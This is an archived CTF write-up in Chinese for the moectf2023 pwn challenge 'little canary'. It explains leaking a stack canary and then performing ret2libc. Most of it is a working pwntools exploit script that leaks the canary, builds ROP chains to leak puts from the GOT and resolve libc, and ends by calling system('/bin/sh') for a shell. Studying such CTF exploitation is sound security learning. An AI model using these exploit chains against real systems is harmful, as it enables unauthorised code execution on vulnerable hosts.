---
title: moectf2023 - little canary
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/25/little_canary
published_at: '2023-09-25'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:81ccc3b34991d1711525965c69a3452a84c146a58ade6eef3b8f29fbad8813f2
---

> **原文标题**：moectf2023 - little canary
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/25/little_canary>
> **发布日期**：2023-09-25 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`pwn`, NX on, PIE off, Canary on, RELRO partial
ghidra分析为64位程序

## 解题思路

先溢出字符数组读取Canary的值

Canary的第一字节是\0，需要先覆盖才能打印出后面内容，之后还要还原

获取canary的值后就可以考虑rop
由于不存在后门且开了NX，所以后面根据ret2libc做即可

## EXPLOIT

```iseeu
import LibcSearcher
from pwn import *

sh = remote('localhost', 43655)

# payload 1
sh.sendline(b'0'*68 + b'FLAG') # override the canary first byte '\0' with '\n'

sh.recvuntil(b'FLAG\n') # skip
canary = u64(b'\0' + sh.recvline()[:7]) # restore the overrided '\0'

elf = ELF('canary')
putsPlt = elf.plt['puts']
putsGot = elf.got['puts']
popRdiAddr = 0x00401343
vulnAddr = elf.symbols['vuln']

# payload 2
sh.sendline(b'0'*72 + p64(canary) + b'0'*8 + p64(popRdiAddr) + p64(putsGot) + p64(putsPlt) + p64(vulnAddr))

sh.recvline() # skip
putsGotAddr = u64(sh.recvline()[-7:-1] + b'\0\0')
libc = LibcSearcher.LibcSearcher("puts", putsGotAddr & 0xfff)
libcBase = putsGotAddr - libc.dump("puts")
shstrAddr = libcBase + libc.dump("str_bin_sh")
systemAddr = libcBase + libc.dump("system")
retAddr = 0x004012b9

# payload 3
sh.sendline(b'skip this input')

# payload 4
sh.sendline(b'0'*72 + p64(canary) + b'0'*8 + p64(popRdiAddr) + p64(shstrAddr) + p64(retAddr) + p64(systemAddr))

sh.interactive()
```

Done.
